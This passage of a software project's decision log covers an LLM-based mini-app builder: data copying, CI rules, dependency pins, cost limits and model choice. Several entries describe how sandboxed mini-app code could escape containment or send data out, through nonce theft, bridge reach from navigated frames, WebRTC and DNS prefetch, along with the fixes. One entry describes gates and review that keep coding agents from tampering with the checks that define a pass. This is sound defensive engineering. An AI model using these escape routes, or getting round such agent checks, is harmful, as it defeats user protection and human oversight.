  (`quick_check` = `ok`, and its `_meta` is a superset of the source's accumulated schema). kv and every table, retired
  columns included, ride in the one file; record ids and the burned-id floor carry over unchanged.
- **Commit and crash safety.** The launcher entry is the commit point. A journal record (`DataCopyJournal`) is written before
  any byte of the copy; `sweepDataCopies` runs at launch before any realm binds and deletes the store of any journalled id
  with no entry. A crash leaves no copy or a complete one.
- **API.** `StoreAccess.fork(entry, versionId?, { data: 'fresh' | 'copy' })` (`shareData` deleted; every result has no
  `storageGroupId`), `continueSharingData(entry)` for rewind continuations only, `readonly canCopyData` (true exactly
  when the copy seam is injected; false → "Make a copy" is fresh with no question), and `hasSavedData(entry)` (rulings 3 and
  40): an original that has saved nothing is copied fresh without asking. When no version of any app sharing the store ever
  declared `storage` (its record's manifest, each timeline version's saved `manifest.json`; a version saved without one
  counts as declaring), the answer is `false` and nothing is touched: no store is opened and no file is created. Otherwise
  the store is opened and its kv and collection rows are counted (`_meta` never counts); that open may leave an empty
  file, which is never deleted. A read that throws or rejects answers `true` (ask), never "nothing saved".
- **Failure.** `DataCopyError` kinds `no_space` / `source_unreadable` / `verify_failed` / `io` each show plain copy and
  offer "Start fresh"; nothing falls back to an empty copy silently. The copy runs under the app's busy slot.
- **History from an older version.** "Copy the data" copies the current data under the older code; when that version would
  hide fields, the question says so under its answers ("If you copy the data, this version won't show some of it. It isn't
  deleted.").
- **Legacy shared copies untouched.** Records carrying `storageGroupId` (#52) keep sharing; refcounted delete still keeps the
  group's store until its last member goes. Copying one with "Copy the data" yields an independent app holding the group's
  data. No migration runs.
- **Device probe (tasks 5.1–5.2, Android emulator-5560 and an iOS 27 simulator).** A second op-sqlite connection snapshots a
  store an engine holds open and writes to (D8's fallback not needed). The live writer's `database is locked` race (#165)
  is fixed by `PRAGMA busy_timeout = 5000` on every connection (0 failed writes in 5 runs per platform). `getDbPath` puts
  the copy beside its source on both platforms. A 70 MB store copies in 176–595 ms on Android and 162–413 ms on iOS (budget 5 s), `quick_check` `ok`. A
  SIGKILL right after `VACUUM INTO` returns loses nothing (D2's commit-transaction fallback not needed); power loss was not
  testable on emulators.

#52's storage groups now serve rewind continuations only (`build-lifecycle.ts` calls `continueSharingData`).

### 85. A storage-group member becomes independent only by copying it; the index is the authority for an existing entry `[DECIDED — openspec: separate-shared-data; answers #160; narrows nothing in #52 or #53]`

There is no "Separate the data" action, in place or automatic. A person who wants an app that no longer shares saved data
makes a copy of the member with "Make a copy" → "Copy the data" (#84), then deletes the member; the refcounted delete
keeps the group's store while any entry resolves to it. The route works the same from a sharer, the last member and the
founder.

- **Why not in place.** A rewind continuation and a legacy shared copy have the same record shape, so no code can
  separate one and spare the other, and an automatic pass would unshare every continuation. Nobody outside the team is
  known to hold a legacy shared copy. An in-place leave gives up the immutability of membership (#52 D3) to keep the
  tile's identity, and serves neither the founder (its id names the group file) nor a last member. The runner-up is
  designed in `openspec/changes/separate-shared-data/design.md` D11, so adopting it later is one proposal pass.
- **The index is the authority for an existing entry.** `StoreAccess.update`, `fork` and `continueSharingData` re-read
  the entry from the index first inside their `serial(repo)` section, before any version-store, journal, index or file
  write. An entry the index no longer holds is refused with `AppGoneError` and nothing is written: a build that lands
  after its app's delete completed is dropped like a stopped change (record and journal removed) and never brings the app back. `update` writes the
  index's `storageGroupId` (present or absent), never the caller's; `fork` copies from, and `continueSharingData` joins,
  the group of the index's record. `remove` still takes the caller's entry (a purge finishes from its marker's copy).
- **A new entry is committed by one write.** `AppIndex.put` appends a new id to `order` before writing its record, so a
  death between the two leaves an order id with no record, which reads as no entry; the launch sweep then deletes a
  half-committed copy's store. A record an older build left out of `order` is listed again when next put.
- **The copy question for a sharer** is asked of the store it resolves to (`hasSavedData` over `engineAppId(entry)`), so
  it is never skipped for a sharer with data in its group.

Pinned by `src/host/launcher/test/shared-group.suite.ts` (the `index authority:`, `index:` and `group route:` cases).

### 86. The verdict nonce goes out once per iframe, and only through what the loader captured before app code ran `[BUILT — security fix, 2026-11-19; docs/security/2026-11-19-verdict-channel.md; tightens #37's constraint #4]`

**Context:** an audit showed a mini-app could sign its own containment verdict: the outer page answered
every `hello` with the nonce, into the realm where app code listens, and the loader read the live
`window.parent` (a [Replaceable] attribute) on every post. Ten more routes to the same result
followed from the same root: after delivery every global and built-in prototype in the realm is the
bundle's, so anything the nonce or the frame envelope passes through, read live, is a leak, a relabel,
a reroute or a silence. The synthetic run trusts the outer page's `trusted` tag, so its containment
check could be fooled. No containment leg was affected.

- **One handshake per iframe.** The outer page answers a `hello` only from the current iframe and
  only the first time since that iframe was created; the loader's `hello` is always first. Every later
  `hello` is a `rejected-forgery`. Authenticated frames must come from the current iframe, after the
  handshake. No CSPRNG means no nonce and no verdict, never a guessable nonce.
- **The loader's trusted path is captured at load.** Parent window and its `postMessage`,
  `Reflect.apply`, JSON, `Promise.prototype.then`, `requestAnimationFrame`, the `MessageEvent`
  getters, React/ReactDOM and the mount root. Frames are built by concatenation around a head made
  once from the init frame; payloads are copied as plain own data first; host frames are read by own
  property. The generation count is closure state (`window.__whimGeneration` is a read-only view),
  `window.__whimAfterBundle` is non-writable, and nothing is delivered before the handshake.
- **Channel (a) defers its baked bundle** to after the init frame (the parser-inserted script only
  defines it), so no app code is listening when the nonce arrives.
- **Not claimed:** the probes still measure the realm after the app ran, with its live built-ins, so
  app code can bend what they observe without the nonce. The verdict detects regressions in the
  platform legs; it does not prove a hostile app stayed contained. A pre-delivery probe run is the
  candidate fix (open, owner decision). Also open: whether Android injects the native bridge into a
  frame the mini-app navigates to (security doc, last section).

Pinned by `invariants/sandbox-isolation/verdict-channel.mjs` (`npm run invariants` §3c: twelve
attacks and two negative controls that patch the fix out) and `synthrun/test/acceptance.ts`
(`stolen nonce`).

### 87. The gate's tamper tripwire guards the control plane only; product config is agent-editable `[DECIDED — owner, 2026-11-20; narrows the CONFIG_SET half of the 2026-09-21 protected-file retirement]`

The pinned-BASE tripwire in `scripts/gate.sh` refused to run while `package.json`, the lockfile,
tsconfig, eslint, knip, babel or metro config differed from the base commit. It was built for
weaker agents, on the premise that touching those files signals an agent cheating its way to
green. In practice it blocked legitimate work (any dependency change, any lint-config fix) and
forced an attended bootstrap commit for each one.

- **`CONFIG_SET` now holds only what defines "pass":** the gate scripts, `fixloop.sh`,
  `worktree.sh`, the removal ratchet, `.claude/{hooks,settings.json,agents,commands}`, `.codex`,
  `build/`, `invariants/`. It equals `fixloop.sh`'s `CLASS2`.
- **Class-1 product config is agent-editable.** `fixloop.sh integrity` lists Class-1 changes and
  no longer exits 3 (ungranted) or 6 (needs ratification). The per-worktree grant step is retired.
- **The control that replaces the block is review.** The reviewer's check-weakening scan
  (`.claude/agents/reviewer.md` step 5) flags HIGH any rule turned off, strictness loosened,
  knip `ignore` added to silence a finding, gate script dropped, or dependency added that the plan
  doesn't name. The removal ratchet still catches deleted or shrunk checks.

### 88. Every dependency is on its latest stable release or carries a documented pin `[BUILT — openspec: upgrade-to-latest-dependencies; supersedes the Node 22 pin in DEVLOG]`

**Policy.** A dependency is on its latest stable release, or has an entry in `dependency-pins.json`
(package, range, reason, lift condition). Prereleases are never the target. The fast gate checks the
pin file offline (each pinned package is declared by some workspace; every entry has a range, a
reason and a lift, with no duplicate entries and no unknown fields; the range has an upper bound;
the lockfile's resolved version lies inside the range). `npm run deps:audit` is the networked check against npm `latest` and runs outside the
gates: it exits 1 on any lag not covered by a pin.

**Waves as run.**
- W1: tooling and the pin register (`scripts/deps-audit.mjs`, `dependency-pins.json`).
- W2: Node 26 (`engines >=26`, `.nvmrc`, CI) and the server deploy on it.
- W3: React Native 0.88.1, JS then Android then iOS. W4 folded in: op-sqlite 19.0.5, because RN
  0.88.1's iOS build cannot compile op-sqlite 16.x.
- W5: esbuild 0.28, Playwright 1.65.1 (Chromium 159), CI on ubuntu-26.04. CI runs the lockfile's
  `node_modules/.bin/knip` and `openspec`, never `npx`.
- W6: ESLint 9 flat config (`eslint.config.mjs`) and Prettier 3.
- W7: docs and closure (this entry, CLAUDE.md, release docs).

**Initial pin register.**
- `@fission-ai/openspec` `^1`: 2.x fails `validate --all --strict` on 66 of 67 specs and moves
  skills to `.agents/skills/`. Lift: the change that migrates the spec corpus to 2.x validation.
- `@babel/core` `^7`: RN's babel preset and Metro need 7; Babel 8 is ESM-only. Lift: an RN release
  supporting Babel 8.
- `@babel/runtime` `^7`: `metro-runtime` needs 7; moves with `@babel/core`. Same lift.
- `typescript` `^6.0.3`: 7.0 has no compiler API, which the server checker, `checks/`,
  typescript-eslint and knip import. Lift: a stable 7.x with a compiler API typescript-eslint supports.
- `metro-symbolicate` `^0.87`: must match the Metro line RN 0.88.1 resolves. Lift: an RN release on
  Metro 0.88+.
- `@react-native-community/cli` and `cli-platform-android` `~20.2.0`: the RN 0.88 template pins them
  and CLI 21 states no 0.88 support. Lift: a template pinning CLI 21, or notes stating 0.88 support.
- `eslint` `^9.39`: `@react-native/eslint-config` 0.88.1 and `eslint-plugin-react-native` 5.0.0
  peer at most ESLint 9 (9.39.x is marked deprecated upstream). Lift: an
  `@react-native/eslint-config` release peering ESLint 10.

**npm `overrides`** (recorded in DEVLOG.md "Root `overrides`", since the pin file rejects packages no
workspace declares): `eslint-plugin-ft-flow ^3.0.11` under `@react-native/eslint-config` (2.0.3
calls `context.getAllComments`, removed in ESLint 9), `basic-ftp ^6.2.2`, and
`firebase-tools > gaxios > uuid ^11.1.1` (the last two predate this change, reasons unrecorded).

### 89. RN acts only on messages signed with its WebView's token; the mini-app frame holds no native bridge `[BUILT — openspec: webview-bridge-provenance; closes the device section of docs/security/2026-11-19-verdict-channel.md; extends #86 to the outer page → RN hop]`

**Context:** RN parsed whatever arrived on `ReactNativeWebView` and trusted a `trusted` field any
sender can write. On Android, react-native-webview exposes the bridge with origin rule `"*"` and drops
`isMainFrame`; on an old WebView it falls back to `addJavascriptInterface` (every frame). On device
(System WebView 158) a `data:` document the mini-app frame navigates to **does** see
`ReactNativeWebView`, and on iOS every script-message handler is reachable from every frame.

- **A token per WebView instance.** 16 bytes from the OS CSPRNG through the first-party `WhimRandom`
  TurboModule (`SecureRandom` / `SecRandomCopyBytes`; Hermes has no `crypto`), minted at the instance's
  first `onLoadEnd` and delivered by main-frame `injectJavaScript` of `__whimControl.auth()` at every
  load end; the page accepts it once and keeps it in its orchestration closure. `onLoadStart` is never an
  input: on iOS every `about:blank` iframe fires a spurious load start (the first iOS device run failed
  on it), and iOS's `ReactNativeHistoryShim` handler, reachable from any frame, fires `onLoadEnd`.
  *Rotation rejected:* a repeated load end would swap the token under a running page and drop what it
  had already signed. No secure source → no token → every message dropped, no fallback.
- **Envelope `W1.<token>.<JSON>`, checked before parsing** (constant-time prefix compare) at the head of
  every consumer: the launch host, the pool's slot router (warm answer included), the dev probe and the
  network-deny probe. The page posts unsigned until `auth`, so synthrun, `invariants/` and the desktop
  suites run unchanged; RN drops those posts.
- **In-frame bridge probes are hard.** `neutralize.js` records and removes `ReactNativeWebView` and the
  whole `window.webkit` reach before anything else runs; the loader captures the frozen record (verdict
  side field `bridge`, not counted); three counted `reach` probes check the frame holds only the loader
  stub. 49 → 52 probes. An unremovable bridge fails containment.
- **The navigated-frame exposure probe is diagnostic.** After `auth` the page navigates a hidden probe
  frame to `data:` and reports `navigated` (with what was visible) / `refused` / `timedOut` plus a canary
  result. It never fails containment: the platform decides what a navigated document sees, and the token
  makes that harmless. The result is uploaded as one `info` record under the existing error-details
  consent (fields `exposure`, `webview`; deduped by result). No consent version bump: no category,
  holder, keep period or default changed. The v2 manifest's error-details description was reworded
  without a bump (descriptions aren't diffed; `contract/disclosure/released/v2.json` keeps the text v2
  consenters saw).
- **Native main-frame filter, a second layer.** Android: a `RNCWebView` subclass drops non-main-frame
  posts on the listener path (the fallback path has no frame identity and relies on the token; a
  debug-only `WHIM_FORCE_JS_INTERFACE_BRIDGE` reproduces it). iOS: a swizzle drops sub-frame posts to
  every handler.
- **iOS refuses sub-frame navigations** except `about:srcdoc` and `about:blank` (an allowlist, since
  `blob:`/`javascript:` are the same attack as `data:`). It broke nothing on device. Android does not
  report sub-frame navigations reliably, so it stays unrefused there.
- **`NoBridgeToken` is a host fault:** the crash screen offers Reload and Back only, never "Ask Whim to
  fix it".

Device results and the tests that pin each property: docs/security/2026-11-19-verdict-channel.md
("Evidence", second part; "Pinned by").

### 90. CI runs in full on ready pull requests and on `main`; a draft runs nothing `[DECIDED — owner, 2026-12-21; replaces the change classifier of the closed PR #315]`

A docs-only commit used to cost the same 9½ minutes of CI as code. PR #315 answered that with a classifier that
ran a reduced pipeline for prose-only changes. It was closed: 2,273 lines, and a hole. It judged a PR against its
own base branch, so a docs-only PR stacked on an untested code branch, then retargeted to `main`, kept green checks
for code CI never ran.

- **The draft state is the switch.** `invariants.yml` runs on `opened`, `synchronize`, `reopened` and
  `ready_for_review`, and each job is skipped while the PR is a draft. Nothing looks at what changed, so a green
  check always means the whole pipeline ran.
- **A skipped job must not carry a required name.** GitHub counts a skipped job as a passed required check. Each
  job's `name` is an expression that yields the required name only on a real run. GitHub shows the raw expression
  for a skipped job (measured on PR #318), so either way the required names stay unreported on a draft.
- **Staging branches no longer run CI on push.** That run fired beside the PR's own, twice per push, and would have
  run on drafts. SonarCloud is separate and still analyses drafts.
- **Closure runs CI once, last:** Sonar rounds and history cleanup happen on the draft, then the ready flip runs CI
  on the exact commits to be merged. `fixloop.sh checkverdict` now takes the names of the checks it waits for:
  before, a draft's skipped jobs alone would have read as a settled pass before SonarCloud registered.
- **Cost, accepted:** a problem only CI can see surfaces after the flip, not during Sonar rounds. `gate-full.sh`
  runs locally before every merge into staging. A docs-only push to a ready PR still runs everything; switch it
  back to draft to avoid that.

### 91. The outer page forbids every frame navigation `[BUILT — openspec: outer-page-frame-policy; closes a gap between #74 and #89]`

#74 left WebRTC to neutralization, and #89 left Android's sub-frame navigations unrefused because the token makes a
navigated document's posts harmless. Together they left a way out: a mini-app navigates its own frame to a `data:` or
`blob:` document, neutralization never runs there, and `RTCPeerConnection` sends UDP. Measured on the Android 17 emulator
(System WebView 158, offline release build): `location.href`, a link click and a meta refresh all leaked to both targets,
while the containment verdict still said `contained: true`. `javascript:` did not leak on Android, and iOS refuses all of these natively.

- **`frame-src 'none'` on the outer page.** A frame's self-navigation is checked against its embedder's policy, not its own,
  and the outer page had no CSP at all. With it, all six variants were silent on the same emulator. `about:srcdoc` frames
  are not subject to `frame-src`, so the mini-app still loads.
- **The mini-app frame now inherits the outer CSP too.** A test that weakens only the srcdoc's CSP proves nothing.
- **The exposure probe became a check.** It used to measure what a navigated document can see; the policy refuses it, the
  page recognises its own violation event, and `navigated` on any phone now means the policy isn't enforced there.
- **Lower layers keep their own tests.** The nonce handshake, the token, the probe and the synthetic run's network guards are
  still tested on a page without the outer CSP (`withoutOuterCsp`), beside a case for the page as shipped.
- **A mini-app that navigates its own frame now ends there.** The refused navigation replaces its document. In the synthetic
  run its verdict stays unobserved, so it is never delivered; nothing the SDK offers navigates a frame.
- **Not covered:** physical phones and older WebViews have not been measured.

### 92. No script after the bundle's, and an Android page that can name no host `[BUILT — openspec: sandbox-egress; closes what #74 and #91 left open]`

With #91 in place a mini-app could still get data out on Android. Measured on the Android 17 emulator (System WebView 158,
offline release build, native block on, a DNS server and a TCP/UDP listener as witnesses): `<link rel="preconnect">` resolved
and connected to a host the app names, `<link rel="dns-prefetch">` resolved one, and a `srcdoc` child frame ran scripts in a
realm neutralization never touched and sent WebRTC packets. `frame-src` doesn't apply to `srcdoc`. The verdict still said `contained: true`.

- **Script seal, in the shared page.** The delivered script's first statement tightens the frame's CSP to `script-src 'none'`,
  checks that an inline script is now refused, and throws before app code if it isn't. Child documents inherit the policy at any
  depth, and a policy can't be loosened. The seal needs one bundle per realm, which is how the host already delivers (`reset: true`);
  a second delivery without a reset now reports `accepted: false`.
- ***A nonce for our own scripts rejected:*** app code reads it from `originalPolicy` on any `securitypolicyviolation` event (seen in
  Chromium 159), and from `document.currentScript` while its own script runs.
- **`Connection-Allowlist: ()`, on Android.** The only thing found that stops a DNS prefetch. `x-dns-prefetch-control: off` does not: it governs
  links the user might follow, and `<link rel="dns-prefetch">` ignored it on the device. The header needs a response, so the WebView
  loads `http://whim-runtime.invalid/` and `RuntimePageClient` answers with the HTML. `http` keeps the page out of the secure-context APIs.
  A `sandbox allow-scripts` policy on the response keeps its origin opaque, as in #79. The first version lacked it: the frame drops answers
  from a parent that has an origin, so apps opened, passed containment and could not save or load anything. `runtime:egress-verify` now makes
  a capability call on the page with the headers read from the Kotlin.
- **Dead proxy, on Android.** Every WebView connection goes to `127.0.0.1:1`. The override is asynchronous, so a page waits for the
  platform's confirmation. Without `PROXY_OVERRIDE` no page loads, as on iOS without its rule list; no Whim WebView needs the network.
- **What each one carries.** On pages with one part removed: the seal alone left only DNS prefetch open; the header alone was silent; with
  neither, DNS prefetch and WebRTC leaked and only preconnect stayed shut, by the proxy. All three stay, because WebViews before 153 ignore the header.
- **Siblings.** Eight more routes reached the same three holes (markup-only child frames, handler attributes, frames inside frames, a rewritten
  document, a link inside SVG). Other `<link>` relations, `ping`, `object`/`embed`, CSS and SVG references, media, reporting headers, anchor
  prefetch, `about:blank` windows and `fetchLater`/fenced frames/portals were silent before the change too. All 83 variants are silent now.
- **Checks.** `runtime:egress-verify` (a real UDP socket, a control for each protection) and `webview-egress.suite.ts` (the Kotlin, by mutation).
  Headless Chromium ignores preconnect and DNS prefetch, so only a device can show those. Tests of the layers underneath run on a page
  without the seal (`withoutScriptSeal`), and #91's policy gets a case of its own there, because the seal would hide its loss.
- **Old WebViews (owner, 2026-12-22):** WebView 151 ignores the header and 153 enforces it (152 untested), so on an older one an app can still
  leak through DNS lookups for names it picks. Mini-apps keep running there for now; refuse to run them there before shared apps launch.
- **iOS (simulator, iOS 27.0, 2026-12-22).** The shipped page in a Debug build whose native protection code matches the current source, listeners on
  TCP, UDP and multicast DNS: the 79 variants that need no tap were silent, by host name and by address, and every app ran contained. Without the
  seal, WebRTC in a `srcdoc` child frame sent packets, so iOS had that hole before this change. A saved value survives a restart. macOS WebKit gave
  the same answers. With the native half removed there, preconnect and DNS prefetch leaked, so on Apple's engine the rule list (#74) is what
  stops those two.
- **Not covered:** the four variants that need a tap on Apple's engine, and physical phones.

### 93. The generation server can't outspend its account `[BUILT — openspec: cost-guardrails; closes #321; amends #68's spend controls and #69's provider routing]`

A day's worst case has to be a number the operator picks. A new app cost
$0.0235 on average (12 real runs, 2026-12-22), about 90% of it in the one code-writing call.

- **The account's balance, not only the key's limit.** Admission also reads `GET /api/v1/credits` (an ordinary key may), cached 60 s: under
  $1 new work is refused as `budget_exhausted`, under $5 the owner gets one email a day. A failed reading admits the request, because the
  daily limits and OpenRouter's own `402` still bound spend; 15 minutes of failures emails the owner too.
- **Exhausted credit reads as out of budget everywhere.** The safety check used to answer it with "try again in a moment" and set off no alert.
  It is a `402`, or a `403` that names a spent key limit or budget. **One kind of `402` is temporary:** OpenRouter holds the estimated cost of
  running calls against a share of the credit, and answers `openrouter_in_flight_budget` when that is full. The call then waits as long as
  `Retry-After` asks (at most 60 s for a build's calls, 20 s for clarify and rewrite, the safety check's own 10 s deadline) and after that the
  person is asked to try again shortly. It sets off no alert and doesn't count towards the breaker. Both shapes are from OpenRouter's
  documentation, not seen live.
- **Lower limits, all in `deploy.env`.** 100 builds a day for everyone and 10 per phone, 500 clarify and rewrite calls and 30 of each per phone,
  150 queued safety checks and 12 per phone. A launch day is a config deploy (`docs/deploy.md`, "Daily limits and a launch day").
- **Every call has a `max_tokens`** (code 64,000; the longest seen was 43,800; a rewrite's grows with the request). A cut-off answer is a failed call with its own message, never
  checked or delivered.
- **Two price caps.** `0.10/0.30` USD per million tokens in and out for the short calls, `0.30/1.00` for code and repairs. Throughput
  routing (#69) had been buying the same model for up to $3.65. Under the caps, with `data_collection: 'deny'`, five short calls took
  0.3 to 1.1 s and a safety check cost $0.00002 instead of $0.0002; two drafts ran on Modal's fast endpoint at 550 to 650 tokens a second
  and passed the static checks (2026-12-28). When the providers under the cap refuse or fail before any text
  arrives, the call is sent again uncapped and cheapest first, and the breaker's probe has no cap, so a cap never opens the breaker. One gap is
  left open: a capped provider that goes silent until the time limit still fails that request.
  ***The low cap on code rejected for now:*** it would save about 60%, but a draft would take about 100 s instead of 27 s.
- **No repair after an unchanged file.** One benchmark build bought three repairs of the same length to within a token, almost certainly the same file. The rule for test-budget overruns (#176) is unchanged.
- **The pages service runs at most one instance.**
- **Amended 2026-12-30 (#275, #331): the silent-provider gap is closed.** A provider that sends no output for 15 s on a short call, or 45 s on a draft or
  repair, is given up on, and the call goes out again without the cap (a short one in the operator's own order, a code one cheapest first). Thinking
  is output; keep-alive comments are not. With no cap left to drop, the silence is a timeout: it counts towards the breaker, and a build sends the
  turn once more. The same limits bound a gap in the middle of an answer, which ends the call as a dropped stream. The slowest first output
  measured was 1.7 s on a short call and 1.1 s on a code one (134 calls to 2026-12-22, few of them on the cheap providers), so the limits are 9
  and 40 times that: they cut a stuck provider, not a slow one. Code waits longer because a new try pays for a 15,000-token prompt again.

### 94. Every role runs `deepseek/deepseek-v4.1-flash-1214` `[DECIDED — owner, 2026-12-22; supersedes #69's "Keep both models"]`

The owner moved production to the newer model without finishing the comparison #69 asks for ("just switch everything to the newer model
without concluding the tests"). `WHIM_ENGINEER_MODEL` and `WHIM_REWRITE_MODEL` both name it and the other roles fall back to those two.
Reasoning settings and throughput routing are as in #69.

- **What was measured:** the safety check got 0 of 30 cases wrong, and 9 of 10 benchmark builds were delivered. After the switch one full app
  went through production in 32 s with no repair, every call on the new model.
- **What wasn't:** no blind quality score, so "at least as good as before" is unproven. The new model also writes more, about 20,400 tokens
  a draft against 12,700 for the old one on different prompts, most of it thinking.
- **To reopen it,** finish the comparison with `server/flowbench.mjs` and the judge prompt from #69. To undo it, put
  `deepseek/deepseek-v4.1-flash` (engineer) and `deepseek/deepseek-v4-flash-0731` (rewrite) back in `deploy.env` and deploy. The price caps in
  #93 were set for this model, so look at them again with any change.

### 95. A change of an older version asks where it goes; nothing shares saved data any more `[BUILT — owner direction of 2026-11-07 in #82; openspec: change-from-older-version; issues #184, #211; ends #52's and #53 D5's rewind continuations]`

- **The base travels with the change.** The version a change is made from is settled before the first request and recorded on the attempt. The change lands after
  that version, decided and written in one step on the app's repo, never from what is active by then. ***Rejected:*** reading the active version again at Make it or
  at delivery.
- **The question.** On an older version the making sheet asks, after the words and before anything is sent: change the newest version (the app goes to it first), or a
  copy of this one. The same page serves the tile menu, History, the Whim sheet, "Ask Whim to fix it" and Try again. On the newest version nothing is asked.
  ***Rejected:*** asking before the words; a sheet over the sheet; a notice on the plan, when the words would already be sent.
- **Permission first, then the question.** For a change sent from a running app, the first-run sheet comes before this page, both over the app, and nothing is sent
  before both are answered. Leaving at any step gives the app back with the words kept.
- **A copy lands with its change:** fork, change, data, then the one index write. The data is copied at the landing, so what is saved while it is made is in the copy.
- **A change from a version that is no longer the newest** (two landings of one change) becomes a copy with the app's data, never a version on top of another change.
- **A landed change is recognised by its base,** so one that landed just before Whim was killed is the app's new version at the next launch, not a failure.
- **Entries that already share data keep doing so.** "Shares data" is computed from the stores the installed apps resolve to, so both say it, and the last one left stops.
- **A copy's line begins with the versions up to the one it was copied from,** recorded when the copy is made. "Newest" and "older" are judged on that line, and nothing
  the original gains later is on it. A copy an older build made records the version it is on before it first goes back.
- **The app moves last.** A change is saved on the version it follows and the app moves to it in one write, so a save that fails or is cut short leaves the app where it was.
- **A copy made with its change starts from what the change was written for (#333).** While the change is made, the app can gain a field under the id the change gave to one
  of its own. So the attempt keeps what its request said is stored and declared, and when the change lands on a copy with the app's data, collections and fields outside that
  are left out of the new store and its `_meta` before the entry is written. This is the one place a column is removed. #38 and #40's additive-only rule protects stores code has
  opened; no code has opened this one, and only the store the same copy has just written can be reached. ***Rejected:*** renumbering the change's field (the schema would
  disagree with the saved source); failing the landing (a paid run lost).

### 96. A new entry never takes an id in use; a delivered app outranks its attempt's record `[BUILT — issues #187, #220, #244–#248, #254, #255; extends #85, amends #84]`

- **Ids.** A new entry is refused (`AppIdTakenError`) when an installed app uses its id as its own, as its repo or as its storage group. At launch, before attempts
  are marked interrupted, an attempt for a new app whose id is installed is settled as delivered. ***Rejected:*** a bare refusal, which would make Try again fail for
  good after a death between the install and the record's removal.
- **The caller's entry only names the app,** for every field, and for going back and pinning too.
- **The version store moves last.** Going back and copying write a version's files before any ref, so an unreadable version is refused with nothing moved.
- **A copy says whether it was given data** (`dataCopied`). A copy made by an older build has no mark, so its store is read instead of assuming it is empty.
- **No nameless app.** A blank name is filled from the description, at most 30 characters, else "Your app". The checker's `blank_name` is a warning and never fails a run.
- **A delete that can't be recorded changes nothing and says so.** On the phone a store is deleted, opened empty in its place, read once and deleted again, because
  op-sqlite removes only the `.db` file.

### 97. Every ending of a bundle gets a verdict, and a synthetic run passes only if a screen was shown `[BUILT — issues #273, #274; extends #37's constraint 3 and #92]`

The containment probes ran only from the last line of the delivered script, so a bundle that threw, did not compile, exported nothing or failed to mount ended with
no verdict. The loader now settles each delivery itself after the script returns: one fatal error frame if nothing mounted, then the probes. What the paint and the
verdict use is captured before app code runs.

- **The seal still comes first.** If it did not take, no app code ran and no verdict is given. A missing verdict is a failure.
- **The verdict says the sandbox held, never that the app works.** The synthetic run compares the loader's error frames with the browser's own reports at the end and
  records any the browser did not make. A run with no paint and no recorded error is itself an error.
- ***try/finally in the wrapper rejected:*** it moves source-map lines, doesn't cover a script that doesn't compile, and runs inside the app's own script.

### 98. The sweep's size is capped by count; the clock is only for overruns `[DECIDED — owner's delegation, 2026-12-30; issue #176]`

A run takes at most 45 actions, 40 a screen, below what 45 s covers (0.6 s an action; 0.8 s in the slowest of 22 stored apps, which needs 41). Every screen is still
mounted after the cap. A cap is coverage on the report and one log line, never a diagnostic. With the size capped, a run the clock ends is mostly a hang or an app that
never goes quiet, and an edit can fix both. So an overrun with no other error gets one repair, told what to look for; a second one fails as `run_overran`.

- ***The full three repairs rejected:*** every try spends the whole time budget and a browser slot again.
- ***Raising the time budget rejected:*** a hung candidate would hold a browser slot twice as long, and the limit would still depend on the machine.

### 99. A reattached iOS surface gets its link as a property `[BUILT, device check open — issue #279]`

One React Native runtime outlives scene reconnects and keeps the launch options of its first start. So the link belongs to the surface, not to the runtime:
`reconnectLink` is that connection's URL or null, and its presence means "don't ask for the initial URL". ***Rejected:*** `RCTLinkingManager`'s event, which fires
before the new surface listens.

### 100. A collection id is burned by a saved version's declaration `[BUILT — issue #210; amends #81's floor bullet and #82]`

A collection that only `declaredFields` names has no table yet, and the saved version or the new change may create it first. The checker knows that version's fields but
not their defaults, so a change may reuse the id only with every declared field and a default on every field; otherwise it takes the next free id. One field needs no
default: one the version being changed (`app.schema`) declares without one. That version was accepted against every version before it (#95), so they all hold the field and
whichever opens first creates it; an app never opened can be changed as it is. Where that fails (a version accepted before this rule, or against a store that already held
the field and then copied to start fresh), the change is refused at open like the version it was made from, with no data lost or mixed, and the next change is asked for the
default. The prompt states the same rule from the same functions. ***Sending defaults on the wire rejected:*** one more thing to keep compatible, for the few fields every version shares.

### 101. Admissions queue inside the process, and the daily counter is not sharded `[BUILT — issue #154]`

Every clarify and rewrite admission writes one global counter, so a burst aborted its own Firestore transactions (25 at once: p50 9.9 s, 2026-10-09). With one server
instance the contention is all in one process, so the store runs its admissions and refunds one at a time, waiting at most 5 s for a turn. The transaction still decides.
***Sharding rejected for now:*** it makes every check read N documents to solve a problem only a second instance has. Do it before raising `--max-instances`.

### 102. Shell and SDK rulings of 2026-12-30 `[DECIDED — owner's delegation, 2026-12-30]`

- **The merged first-run sheet is confirmed (#173).** One sheet asks for the terms and for consent as two separate acts, each recorded with its own version. "Full
  details" may start folded, because the part always in view names what is sent, who gets it, why, and what stays on the phone.
- **A running app stays open while Whim asks for permission (#243).** Agreeing continues as if consent had been there; declining returns to the app with the words kept.
- **A terms change always re-runs the store age check (#124).** The stored outcome doesn't say whether a guardian has to be told, and only the store knows. ***Rejected:***
  storing a "guardian applies" flag, which would be age data kept on the phone.
- **Outcome colours come only from the writer's marks (#325, #215).** The phone can't tell "failed" from "nothing failed", nor read other languages.
- **Text and icons.** No positive letter-spacing on iOS, where SF already opens small sizes (#242). Icons beside text scale with it to 150%; header and tile icons stay
  fixed, apart from a sheet's back and close controls (#190).
- **A focused field outranks its row above the keyboard (#194).** When a field and what belongs to it don't both fit, the field alone is kept whole.
- **A keypad keeps its columns at large text (#250).** From 135% a button takes a whole line of its `Row` or two-column `Grid`; in a `Grid` of three or more columns the
  places are the meaning, and stay.
- **The runtime root owns the orb's footprint (#327).** Whatever a mini-app renders ends clear of the orb, with or without a `Screen`.
- **Android pops pushed screens without a preview (#164).** Reopen when react-native-screens' newer stack is stable.

### 103. Gates, versions and the waitlist `[DECIDED — owner's delegation, 2026-12-30; supersedes #50's checkout into the primary tree]`

- **Full gates run in their own worktree, outside the checkout (#74, #284).** Worktrees live in `~/.cache/whim-worktrees/`, with no `node_modules` above them. `gatefull`
  makes one at the committed tip, gates there and removes it, so several runs may be active. The checks run side by side from the gate scripts' own lines, and split
  suites prove from their reports that each suite call ran once. ***Rejected:*** hard-coded check totals, which went stale within a week.
- **The Node major is stated in `.nvmrc` (#287).** Code that can read the file does; a check holds the rest to it.
- **Every npm override is registered** with a reason and a condition to lift it (#290). **OpenSpec stays on 1.x (#285):** requirement length is not a rule here.
- **Joining the waitlist needs the news box.** The list is only for news now, so a signup without it would be kept and never used. Nothing is stored without it.
- **The waitlist's opt-out shadow is gone (#268).** Consent has one stored source; older code refuses the file rather than guess.

